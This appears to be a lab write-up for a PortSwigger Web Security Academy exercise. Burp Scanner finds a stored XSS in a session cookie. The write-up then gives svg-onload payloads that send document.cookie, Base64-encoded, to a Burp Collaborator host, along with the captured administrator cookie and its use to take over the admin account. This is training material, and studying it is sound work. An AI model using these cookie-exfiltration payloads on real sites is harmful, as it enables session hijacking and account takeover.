---
title: "Analysis of Non-standard Data Structures | PortSwigger"
description: >-
  Analysis of Non-standard Data Structures notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: suitcase
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Analysis of Non-standard Data Structures

### Scanning Non-standard Data Structures

{% embed URL="https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-scanning-non-standard-data-structures" %}

**Lab Background**

This lab contains a vulnerability that is difficult to identify manually because it is located in a **non-standard data structure**. /
The objective is to use **Burp Scanner**, in particular the **Scan selected insertion point** functionality, to detect vulnerability, and then manually exploit it to **remove user `carlos`**.

Identifier provided:

* **User**: wiener
* **Password**: peter

**Step 1 – Authentication**

Connect to the application via the login page with the provided credentials.

<figure><img src="../../.gitbook/assets/image (3116).png" alt=""><figcaption></figcaption></figure>

**Step 2 – Targeted Scan at an insertion point**

Instead of running a global scan, a highly targeted scan is performed:

* An authenticated request is intercepted.
* Only the **session cookie value** is selected.

<figure><img src="../../.gitbook/assets/image (3117).png" alt=""><figcaption></figcaption></figure>

* We launch **Burp Scanner → Scan selected insertion point** on this specific element.

This minimalist scan allows to analyze an area rarely tested manually: the internal structure of the cookie.

<figure><img src="../../.gitbook/assets/image (3119).png" alt=""><figcaption></figcaption></figure>

**Step 3 – Vulnerability Detection**

Burp Scanner identifies a vulnerability of type:

* **Cross-Site Scripting (XSS) stored**

The detected payload is injected directly into the session cookie.

<figure><img src="../../.gitbook/assets/image (3120).png" alt=""><figcaption></figcaption></figure>

Example of initial payload detected:

{% code overflow="wrap" %}
```bash
Cookie: session='"><svg/onload=fetch`//uqo5wxufqik239ij6afcc710crik6hu6.oastify/.oastify.com`>:7eQqV1q8zph4P71fADS843xTb5B9ev5V
```
{% endcode %}

**Step 4 – Exfiling the cookie via Burp Collaborator**

We adapt the payload to extract `document.cookie` content to our Collaborator server, encoded in Base64:

{% code overflow="wrap" %}
```bash
Cookie: session='"><svg/onload=fetch(`//uqo5wxufqik239ij6afcc710crik6hu6/.oastify.com/${btoa(document.cookie)}`)>:7eQqV1q8zph4P71fADS843xTb5B9ev5V
```
{% endcode %}

Then we **URL-encode** the payload before injecting:

```bash
'%22%3e%3csvg%2fonload%3dfetch(%60%2f%2fuqo5wxufqik239ij6afcc710crik6hu6%5c.oastify.com%2f%24%7bbtoa(document.cookie)%7d%60)%3e%3a7eQqV1q8zph4P71fADS843xTb5B9ev5V
```

<figure><img src="../../.gitbook/assets/image (3121).png" alt=""><figcaption></figcaption></figure>

**Step 5 – Recovery and decoding of admin cookie**

The Collaborator server receives a request containing the cookie encoded in Base64:

```bash
GET
/c2Vzc2lvbj1hZG1pbmlzdHJhdG9yJTNhelJETWFQTzlaZHhiMGdvZ1NMOTJFMVFOeFFncVQ1dHY7IHNlY3JldD1TTjhvd081cHQ3d2Zsb2IxVkhSWG11U2E1YmI4MmlHWDsgc2Vzc2lvbj1hZG1pbmlzdHJhdG9yJTNhelJETWFQTzlaZHhiMGdvZ1NMOTJFMVFOeFFncVQ1dHY=
```

After decoding, we obtain:

```bash
session=administrator%3azRDMaPO9Zdxb0gogSL92E1QNxQgqT5tv; secret=SN8owO5pt7wflob1VHRXmuSa5bb82iGX; session=administrator%3azRDMaPO9Zdxb0gogSL92E1QNxQgqT5tv
```

<figure><img src="../../.gitbook/assets/image (3122).png" alt=""><figcaption></figcaption></figure>

**Step 6 – Administrator access and final operation**

Using the admin session cookie:

* The interface **admin** is accessed.
* An internal page of **logs** is accessible.
* This page displayed cookies without filtering, which explains the persistence of the **XSS stored**.
* It is then possible to remove the user **carlos** and validate the lab.

<figure><img src="../../.gitbook/assets/image (3123).png" alt=""><figcaption></figcaption></figure>
